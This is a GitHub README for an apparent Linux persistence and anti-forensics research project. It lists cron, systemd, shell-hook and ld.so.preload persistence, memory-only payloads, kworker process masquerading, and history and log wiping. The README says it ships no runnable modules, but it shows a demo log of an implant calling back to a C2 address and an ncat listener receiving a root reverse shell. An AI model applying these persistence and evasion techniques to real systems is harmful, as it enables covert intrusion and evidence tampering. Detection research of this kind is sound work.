<p align="center"><img src="docs/cover.svg" alt="RootX Linux persistence research cover" width="100%"></p>

**Visual guide:** The cover is an editorial project graphic. The technique mapping below explains the research. A new evidence walkthrough will be made from supplied lab artifacts only.

# 👻 RootX — Linux In-Memory Persistence & Anti-Forensics Lab

[![Language](https://img.shields.io/badge/Language-Bash%20%7C%20Linux%20Internals-4EAA25?style=for-the-badge&logo=gnu-bash&logoColor=white)](https://www.gnu.org/software/bash/)
[![Platform](https://img.shields.io/badge/Platform-Linux%20x86__64-E95420?style=for-the-badge&logo=linux&logoColor=white)](https://kernel.org)
[![Techniques](https://img.shields.io/badge/Persistence-65%2B%20Techniques-red?style=for-the-badge)](https://attack.mitre.org)
[![MITRE ATT&CK](https://img.shields.io/badge/MITRE%20ATT%26CK-Defense%20Evasion-orange?style=for-the-badge)](https://attack.mitre.org)
[![License](https://img.shields.io/badge/License-MIT-blue?style=for-the-badge)](LICENSE)

> [!NOTE]
> **Documentation showcase.** This repository contains architecture notes and existing demonstration media. It does not include the executable research modules described below. The media is historical reference material; it is not a reproducible result from this repository.

An advanced offensive and defensive research framework demonstrating **65+ specialized Linux persistence vectors**, **memory-only payload residency**, **process masquerading**, and **anti-forensic log hygiene**.

Built for cybersecurity researchers, malware analysts, and blue team detection engineers to simulate real-world advanced persistent threats (APTs) and design resilient `auditd`, `eBPF`, and filesystem integrity monitoring rules.

---

## ⚡ Core Research Modules

- 🧠 **Memory-Only Ingestion:** Executes payloads strictly within volatile Linux RAM (`/dev/shm`, `memfd_create`) leaving zero residual disk traces on the root filesystem.
- 🔄 **65+ Multi-Layered Persistence Vectors:**
  - **System Initialization:** Systemd services, user generator units, SysV init scripts, rc.local.
  - **Task Schedulers:** User & system crontabs, `/etc/cron.*` directories, systemd timers, at daemon.
  - **User Session & Shell Hooks:** `.bashrc`, `.bash_profile`, `/etc/profile.d/`, PAM authorization hooks, SSH authorized keys command wrappers.
  - **Kernel & Dynamic Linker:** `/etc/ld.so.preload` hooking, udev event rules, kernel module triggers.
- 🎭 **Process Camouflage:** Masquerades running processes as legitimate kernel worker threads (`[kworker/0:1-events]`) and sanitizes `/proc/[pid]/cmdline`.
- 🧹 **Anti-Forensic Sanitization:** Timestamp stomping (`touch -r`), terminal history blinding (`HISTFILE=/dev/null`), and selective log neutralization.

---

## 🏗️ Execution Workflow

```mermaid
flowchart TD
    START["Payload Initialization"] --> MEM["Memory-Only Allocation (/dev/shm)"]
    MEM --> MASK["Process Camouflage & PR_SET_NAME"]
    
    MASK --> PERSIST{"Persistence Selection Layer"}
    PERSIST -->|Vector A| CRON["User & System Crontabs"]
    PERSIST -->|Vector B| SYSTEMD["Systemd User Services & Timers"]
    PERSIST -->|Vector C| SHELL["Profile / Shell Hook Injection"]
    PERSIST -->|Vector D| UDEV["Dynamic Linker & Udev Rules"]
    
    CRON --> HYGIENE["Anti-Forensics & Log Sanitization"]
    SYSTEMD --> HYGIENE
    SHELL --> HYGIENE
    UDEV --> HYGIENE
    
    HYGIENE --> AUDIT["Blue Team Detection & Rule Verification"]
```

---

## 🎯 MITRE ATT&CK® Matrix

| Technique ID | Tactic | Description | Detection Challenge |
| :--- | :--- | :--- | :--- |
| **[T1543.002](https://attack.mitre.org/techniques/T1543/002/)** | Persistence | Systemd Service | Obfuscated unit files and dynamically generated timer triggers |
| **[T1053.003](https://attack.mitre.org/techniques/T1053/003/)** | Persistence | Cron Scheduled Task | Hidden entries across spool directories and `/etc/cron.d/` |
| **[T1546.004](https://attack.mitre.org/techniques/T1546/004/)** | Persistence | Unix Shell Configuration | Shell function wrappers and sourcing remote stealth scripts |
| **[T1036.004](https://attack.mitre.org/techniques/T1036/004/)** | Defense Evasion | Masquerade Task or Process | Forging process titles to resemble legitimate Linux kernel workers |
| **[T1070.003](https://attack.mitre.org/techniques/T1070/003/)** | Defense Evasion | Clear Command History | Unsetting shell memory buffers and redirecting history to `/dev/null` |

---

## 🔬 Repository Scope

Read the architecture and technique mapping below, then inspect the existing PoC images and video. No runnable module is distributed in this repository.

---

## 🎥 Proof of Concept & Artifact Verification

The replacement walkthrough will pair one documented technique with its observable defensive evidence. It will be produced from supplied lab artifacts; this repository contains no runnable modules.

*1. Victim Endpoint — Implant Deployment & Persistence Hooking:*
```text
$ sudo ./kraken3.sh --c2-ip 10.96.88.135 --c2-port 13002

╔══════════════════════════════════════════════════╗
║  GHOST-SHELL v4.0  -  BOOT-SAFE EDITION          ║
║  Red Team Persistence Framework                  ║
║  For authorized use in controlled environments   ║
╚══════════════════════════════════════════════════╝

[2026-09-16 06:54:47] [DEBUG]   Running as root.
[2026-09-16 06:54:47] [INFO]    Checking dependencies ...
[2026-09-16 06:54:47] [SUCCESS] Dependency check complete.
[2026-09-16 06:54:47] [INFO]    C2 Endpoints: [0] 10.96.88.135:13002
[2026-09-16 06:54:47] [INFO]    Stealth Mode : high | Initial Delay: 30s
[2026-09-16 06:54:47] [INFO]    Creating implant directory structure ...
[2026-09-16 06:54:47] [SUCCESS] Directory structure: /usr/lib/systemd/.systemd-resolved-updater
[2026-09-16 06:54:47] [INFO]    Generating encrypted configuration ...
[2026-09-16 06:54:47] [SUCCESS] Reverse shell payloads generated & embedded.
[2026-09-16 06:54:47] [INFO]    Creating regeneration script & watchdog ...
```

*2. Red Team C2 Gateway — Encrypted SSL Callback & Root Escalation:*
```text
nick@nick ~ % ncat -lnvp 13002 --ssl
Ncat: Version 7.99 ( https://nmap.org/ncat )
Ncat: Listening on 0.0.0.0:13002
Ncat: Connection from 10.96.88.204:34280.
bash: cannot set terminal process group (19435): Inappropriate ioctl for device
bash: no job control in this shell
root@kali:/# whoami
root
root@kali:/# id
uid=0(root) gid=0(root) groups=0(root)
root@kali:/# 
```

---

## ⚖️ Legal & Ethical Policy

**RootX is developed exclusively for authorized research, purple team exercises, and defensive validation.** It is intended solely for security professionals testing environments they own or have formal authorization to audit. Unauthorized access or execution on unapproved systems violates international computer crime legislation.

**Author:** Prince Gaur ([LinkedIn](https://www.linkedin.com/in/mr-n1ck/) · [GitHub](https://github.com/Mr-N1ck))
